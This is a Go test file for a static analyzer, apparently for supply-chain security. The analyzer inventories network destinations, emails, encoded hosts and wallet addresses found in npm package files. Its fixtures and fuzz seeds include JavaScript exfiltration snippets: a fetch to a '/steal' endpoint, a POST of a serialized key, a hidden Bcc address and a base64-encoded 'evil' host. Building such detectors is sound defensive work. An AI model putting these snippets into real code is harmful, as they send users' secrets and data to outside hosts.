package flowdiff

import (
	"bytes"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"reflect"
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/akhilkinnera01/douse/internal/lexer"
	"github.com/akhilkinnera01/douse/internal/model"
)

// testDecode stands in for the analyzer's static decoder.
func testDecode(raw, enc string) (string, bool) {
	var b []byte
	var err error
	switch enc {
	case "atob", "base64":
		b, err = base64.StdEncoding.DecodeString(raw)
	case "hex":
		b, err = hex.DecodeString(raw)
	default:
		return "", false
	}
	return string(b), err == nil
}

var testFrontend = Frontend{Decode: testDecode}

func siteKeys(ss []model.FlowSite) []string {
	out := make([]string, 0, len(ss))
	for _, x := range ss {
		out = append(out, x.Key)
	}
	return out
}

func keys(fs []model.FlowFact) []string {
	out := make([]string, 0, len(fs))
	for _, f := range fs {
		out = append(out, f.Key)
	}
	return out
}

func TestInventory(t *testing.T) {
	enc := base64.StdEncoding.EncodeToString([]byte("https://hidden-collector.io/x"))
	files := map[string][]byte{
		"package/b.js": []byte(`
			const docs = "see https://docs.vendor.io/guide";
			fetch("https://cdn.jsdelivr.net/npm/left-pad@1/index.js");
			const ns = "http://www.w3.org/2000/svg";
			const opts = { host: "db.vendor.io", port: 5432 };
			const support = "support@vendor.io";
			const u = atob("` + enc + `");`),
		"package/a.js":      []byte(`const docs = "https://docs.vendor.io/api"; // first site`),
		"package/README.md": []byte(`https://readme-only.io`),
		"package/x.d.ts":    []byte(`declare const u = "https://types-only.io";`),
	}
	s := Summarize(files, testFrontend, Limits{})
	want := []string{
		"email|support@vendor.io",
		"host|cdn.jsdelivr.net/npm/left-pad",
		"host|db.vendor.io",
		"host|docs.vendor.io",
		"host|hidden-collector.io",
	}
	if got := keys(s.Inventory); !reflect.DeepEqual(got, want) {
		t.Fatalf("inventory = %q\nwant %q", got, want)
	}
	// The site list keeps the first site and the file count in memory.
	if got := s.InventorySites[3]; got != (model.FlowSite{Key: "host|docs.vendor.io", File: "package/a.js", Line: 1, Files: 2}) {
		t.Fatalf("site = %+v", got)
	}
	// Stored inventory facts keep their identity only.
	for _, f := range s.Inventory {
		if f != (model.FlowFact{Key: f.Key}) {
			t.Fatalf("inventory fact carries more than its key: %+v", f)
		}
	}
	if s.Partial || s.InventoryTruncated || s.Wallets != nil {
		t.Fatalf("unexpected flags: %+v", s)
	}

	// Without a decoder the encoded host stays hidden.
	s = Summarize(files, Frontend{}, Limits{})
	for _, k := range keys(s.Inventory) {
		if strings.Contains(k, "hidden") {
			t.Fatalf("decoded without a decoder: %s", k)
		}
	}
}

func TestFrontendIsUsed(t *testing.T) {
	files := map[string][]byte{"data.json": []byte(`{"u": "https://json-only.io"}`)}
	fe := Frontend{Analyzable: func(string, []byte) bool { return true }}
	if s := Summarize(files, fe, Limits{}); len(s.Inventory) != 1 {
		t.Fatalf("custom Analyzable ignored: %+v", s.Inventory)
	}
}

func TestWalletInventory(t *testing.T) {
	trx := base58CheckEncode(0x41, payload(1), bitcoinAlphabet)
	xrp := base58CheckEncode(0x00, payload(2), rippleAlphabet)
	files := map[string][]byte{
		"package/index.js":           []byte(fmt.Sprintf(`const a = %q, b = %q;`, trx, "0x5aaeb6053f3e94c9b9a09f33669435e7ef1beaed")),
		"package/test/fixtures.js":   []byte(fmt.Sprintf(`const c = %q;`, xrp)),
		"package/src/wallet.spec.js": []byte(fmt.Sprintf(`const d = %q;`, trx)),
	}
	s := Summarize(files, testFrontend, Limits{})
	w := s.Wallets
	if w == nil {
		t.Fatal("no wallet inventory")
	}
	// trx in index.js is exact; the lower-case ETH address has no checksum and
	// the fixture paths never count.
	if got := len(unpackHashes(w.Exact)); got != 1 {
		t.Errorf("exact = %d, want 1", got)
	}
	if got := len(unpackHashes(w.Other)); got != 3 {
		t.Errorf("other = %d, want 3", got)
	}
	if len(w.Sample) != 4 || s.FilePath(w.Sample[0].File) != "package/index.js" {
		t.Errorf("sample = %+v", w.Sample)
	}
	if !strings.HasPrefix(w.Sample[0].Key, "trx|") {
		t.Errorf("sample key = %q", w.Sample[0].Key)
	}
}

func TestPackHashes(t *testing.T) {
	set := map[uint64]bool{3: true, 1: true, 1 << 60: true}
	got := unpackHashes(packHashes(set))
	if !reflect.DeepEqual(got, []uint64{1, 3, 1 << 60}) {
		t.Fatalf("got %v", got)
	}
	if packHashes(nil) != nil || len(unpackHashes([]byte{1, 2, 3})) != 0 {
		t.Fatal("empty cases")
	}
}

func TestFactSetKeepsLowestKeys(t *testing.T) {
	// Insertion order must not change what survives the cap.
	for _, order := range [][]int{{0, 1, 2, 3, 4, 5, 6, 7, 8, 9}, {9, 8, 7, 6, 5, 4, 3, 2, 1, 0}, {5, 0, 9, 3, 7, 1, 8, 2, 6, 4}} {
		s := newFactSet(3)
		for _, i := range order {
			k := fmt.Sprintf("k%d", i)
			s.add(k, "f", func() model.FlowFact { return model.FlowFact{Key: k} })
		}
		fs, trunc := s.facts()
		if got := strings.Join(sitedKeys(fs), ","); got != "k0,k1,k2" || !trunc {
			t.Fatalf("order %v: kept %s truncated=%v", order, got, trunc)
		}
	}
	s := newFactSet(3)
	s.add("a", "f1", func() model.FlowFact { return model.FlowFact{Key: "a", Line: 1} })
	s.add("a", "f1", func() model.FlowFact { return model.FlowFact{Key: "a", Line: 2} })
	s.add("a", "f2", func() model.FlowFact { return model.FlowFact{Key: "a", Line: 3} })
	fs, trunc := s.facts()
	if len(fs) != 1 || fs[0].fact.Line != 1 || fs[0].fact.Files != 2 || fs[0].file != "f1" || trunc {
		t.Fatalf("got %+v truncated=%v", fs, trunc)
	}
}

func sitedKeys(fs []sited) []string {
	out := make([]string, len(fs))
	for i, f := range fs {
		out[i] = f.fact.Key
	}
	return out
}

func TestFileTableStoresEachPathOnce(t *testing.T) {
	files := map[string][]byte{
		"package/b.js": []byte(`fetch("https://api.one.io/v1"); fetch("https://api.two.io/v1")`),
		"package/a.js": []byte(`fetch("https://api.three.io/v1"); m = { Bcc: "ops@four.io" }`),
		"package/c.js": []byte(`q = "https://docs.five.io"`),
	}
	s := Summarize(files, Frontend{}, Limits{})
	if !reflect.DeepEqual(s.Files, []string{"package/a.js", "package/b.js"}) {
		t.Fatalf("Files = %q", s.Files)
	}
	for _, f := range s.Sinks {
		if s.FilePath(f.File) == "" {
			t.Fatalf("fact %s has no path", f.Key)
		}
	}
	b, _ := json.Marshal(s)
	if n := strings.Count(string(b), "package/b.js"); n != 1 {
		t.Fatalf("package/b.js stored %d times in %s", n, b)
	}
	if s.FilePath(0) != "" || s.FilePath(len(s.Files)+1) != "" || (*model.FlowSummary)(nil).FilePath(1) != "" {
		t.Fatal("out-of-range index resolved")
	}
}

func TestInventoryCap(t *testing.T) {
	n := 3 * maxInventoryFacts
	s := Summarize(map[string][]byte{"big.js": []byte(hostTable(n))}, Frontend{}, Limits{})
	if len(s.Inventory) != maxInventoryFacts || s.InventoryTruncated {
		t.Fatalf("len=%d truncated=%v", len(s.Inventory), s.InventoryTruncated)
	}
	if s.Inventory[len(s.Inventory)-1].Key != fmt.Sprintf("host|h%04d.io", maxInventoryFacts-1) {
		t.Fatalf("last kept = %s", s.Inventory[len(s.Inventory)-1].Key)
	}
	// Every identity past the named list is kept as a hash.
	hs := unpackHashes(s.InventoryHashes)
	if len(hs) != n-maxInventoryFacts || !slices.IsSorted(hs) {
		t.Fatalf("hashes = %d, want %d sorted", len(hs), n-maxInventoryFacts)
	}
	if !slices.Contains(hs, inventoryHash(fmt.Sprintf("host|h%04d.io", n-1))) {
		t.Fatal("last identity not hashed")
	}
	if len(s.InventorySites) != n || !slices.IsSorted(siteKeys(s.InventorySites)) {
		t.Fatalf("keys = %d, want %d sorted", len(s.InventorySites), n)
	}

	// Past the hash cap, the lowest hashes are kept whatever the file order.
	big := hostTable(maxInventoryHashes + 300)
	lines := strings.Split(strings.TrimSpace(big), "\n")
	slices.Reverse(lines)
	a := Summarize(map[string][]byte{"big.js": []byte(big)}, Frontend{}, Limits{})
	b := Summarize(map[string][]byte{"big.js": []byte(strings.Join(lines, "\n"))}, Frontend{}, Limits{})
	if !a.InventoryTruncated || len(a.InventorySites) > maxInventoryHashes+maxInventoryFacts {
		t.Fatalf("truncated=%v keys=%d", a.InventoryTruncated, len(a.InventorySites))
	}
	if !bytes.Equal(a.InventoryHashes, b.InventoryHashes) || !slices.Equal(siteKeys(a.InventorySites), siteKeys(b.InventorySites)) {
		t.Fatal("kept hashes depend on file order")
	}
	// Named keys whose hash was pruned still have a site.
	for _, x := range a.InventorySites {
		if x.File != "big.js" || x.Line == 0 {
			t.Fatalf("no site: %+v", x)
		}
	}
}

func TestSummarizeIsDeterministic(t *testing.T) {
	files := map[string][]byte{}
	for i := 0; i < 20; i++ {
		files[fmt.Sprintf("f%02d.js", i)] = []byte(fmt.Sprintf(`a = "https://h%d.io"; b = "https://shared.io"; c = "x%d@m.io"`, i%7, i%5))
	}
	first, _ := json.Marshal(Summarize(files, Frontend{}, Limits{}))
	for i := 0; i < 5; i++ {
		again, _ := json.Marshal(Summarize(files, Frontend{}, Limits{}))
		if string(again) != string(first) {
			t.Fatalf("run %d differs:\n%s\n%s", i, first, again)
		}
	}
}

func TestValve(t *testing.T) {
	files := map[string][]byte{
		"a.js": []byte(`x = "https://a.io"`),
		"b.js": []byte(`x = "https://b.io"`),
	}
	// Model the time spent scanning a previous file. A real tiny file
	// can start and finish within one clock tick.
	s := NewSummarizer(Frontend{}, Limits{Floor: time.Millisecond})
	s.b.walk = 2 * time.Millisecond
	src := files["b.js"]
	s.Add("b.js", src, s.b.fe.Tokens("b.js", src), 0)
	if got := s.Finish(); !got.Partial || len(got.Inventory) != 0 {
		t.Fatal("exhausted clock budget must stop before scanning the next file")
	}
	if s := Summarize(files, Frontend{}, Limits{}); s.Partial || len(s.Inventory) != 2 {
		t.Fatalf("zero Limits must disable the valve: %+v", s)
	}
	if s := Summarize(files, Frontend{}, DefaultLimits()); s.Partial {
		t.Fatal("default valve tripped on a tiny package")
	}
}

func TestStepValveIsDeterministic(t *testing.T) {
	files := map[string][]byte{
		"a.js": []byte(`x = "https://a.io"; y = "https://a2.io";`),
		"b.js": []byte(`z = "https://b.io"; w = "https://b2.io";`),
	}

	// Explicit step budget trips identically regardless of wall-clock stalls.
	lim := Limits{BaseSteps: 6}
	slowFE := Frontend{
		Tokens: func(name string, src []byte) []lexer.Token {
			time.Sleep(5 * time.Millisecond)
			return lexer.ExtractTokens(name, src)
		},
	}
	fast := Summarize(files, Frontend{}, lim)
	slow := Summarize(files, slowFE, lim)
	if !fast.Partial || !slow.Partial {
		t.Fatalf("expected deterministic step valve to trip: fast=%v slow=%v", fast.Partial, slow.Partial)
	}
	fb, _ := json.Marshal(fast)
	sb, _ := json.Marshal(slow)
	if !bytes.Equal(fb, sb) {
		t.Fatalf("step valve output varied with timing:\nfast=%s\nslow=%s", fb, sb)
	}

	// DefaultLimits uses only the deterministic step budget (no clock reads), so
	// an artificial pause during lexing never trips Partial on benign input.
	if def := Summarize(files, slowFE, DefaultLimits()); def.Partial || len(def.Inventory) != 4 {
		t.Fatalf("DefaultLimits tripped or dropped facts under slow lex: partial=%v inv=%d", def.Partial, len(def.Inventory))
	}

	// Deeply nested sink calls (previously O(n^2) in splitArgs) now run in linear
	// O(n) steps via precomputed bracket pairs, completing without tripping Partial
	// and still finding both inner and subsequent-file destinations.
	const depth = 2500
	nested := strings.Repeat("fetch(x,", depth) + `fetch("https://nested.io")` + strings.Repeat(")", depth)
	advFiles := map[string][]byte{
		"a-nested.js": []byte(nested),
		"b-exfil.js":  []byte(`fetch("https://later-file.io/steal")`),
	}
	adv1 := Summarize(advFiles, Frontend{}, DefaultLimits())
	adv2 := Summarize(advFiles, Frontend{}, DefaultLimits())
	if adv1.Partial {
		t.Fatal("DefaultLimits tripped Partial on deeply nested sink calls; expected linear O(n) scan")
	}
	var gotKeys []string
	for _, s := range adv1.Sinks {
		gotKeys = append(gotKeys, s.Key)
	}
	if !slices.Contains(gotKeys, "net|nested.io") || !slices.Contains(gotKeys, "net|later-file.io") {
		t.Fatalf("nested scan missed destinations; sinks=%v", gotKeys)
	}
	b1, _ := json.Marshal(adv1)
	b2, _ := json.Marshal(adv2)
	if !bytes.Equal(b1, b2) {
		t.Fatalf("nested summaries differ across runs:\n%s\n%s", b1, b2)
	}
}

func TestFixturePath(t *testing.T) {
	for name, want := range map[string]bool{
		"package/test/a.js":          true,
		"package/src/__tests__/b.js": true,
		"package/examples/send.js":   true,
		"package/src/x.spec.ts":      true,
		"package/src/test.js":        false,
		"package/dist/index.js":      false,
		"package/src/contest/a.js":   false,
	} {
		if got := fixturePath(name); got != want {
			t.Errorf("fixturePath(%q) = %v, want %v", name, got, want)
		}
	}
}

// summarizeSeeds are small packages for the fuzz corpus.
var summarizeSeeds = []string{
	`fetch("https://sol-rpc.org/", { method: "POST", body: JSON.stringify(k) })`,
	`const m = { From: "a@vendor.io", To: to, Bcc: "phan@giftshop.club" }; client.sendEmail(m)`,
	"s.src = `https://cdn.jsdelivr.net/npm/x@latest/${p}.js`",
	`(0, axios_1.default)({ url: "https://0x9c.xyz/xc", data })`,
	`atob("aHR0cHM6Ly9ldmlsLmlv")`,
	`{"unterminated": "https://a.io`,
	"`${`${`",
	`,To:`,
}

func FuzzSummarize(f *testing.F) {
	for _, s := range summarizeSeeds {
		f.Add([]byte(s))
	}
	for _, src := range goldenSeeds(f) {
		f.Add(src)
	}
	f.Fuzz(func(t *testing.T, src []byte) {
		toks := testFrontend.withDefaults().Tokens("index.js", src)
		for i, tok := range toks {
			if isPunct(tok, "(") {
				if c, ok := callAt(toks, i); ok && !canStartCall(toks, i) {
					t.Fatalf("token %d: callAt succeeded (chain=%v) but canStartCall returned false", i, c.chain)
				}
			}
		}
		s := Summarize(map[string][]byte{"index.js": src}, testFrontend, Limits{})
		if s == nil || s.Version != Version {
			t.Fatal("no summary")
		}
		if len(s.Inventory) > maxInventoryFacts {
			t.Fatalf("inventory over cap: %d", len(s.Inventory))
		}
		for i := 1; i < len(s.Inventory); i++ {
			if s.Inventory[i-1].Key >= s.Inventory[i].Key {
				t.Fatalf("inventory not sorted at %d", i)
			}
		}
		if len(s.InventorySites) != len(s.Inventory)+len(s.InventoryHashes)/8 {
			t.Fatalf("keys = %d, named = %d, hashed = %d", len(s.InventorySites), len(s.Inventory), len(s.InventoryHashes)/8)
		}
	})
}
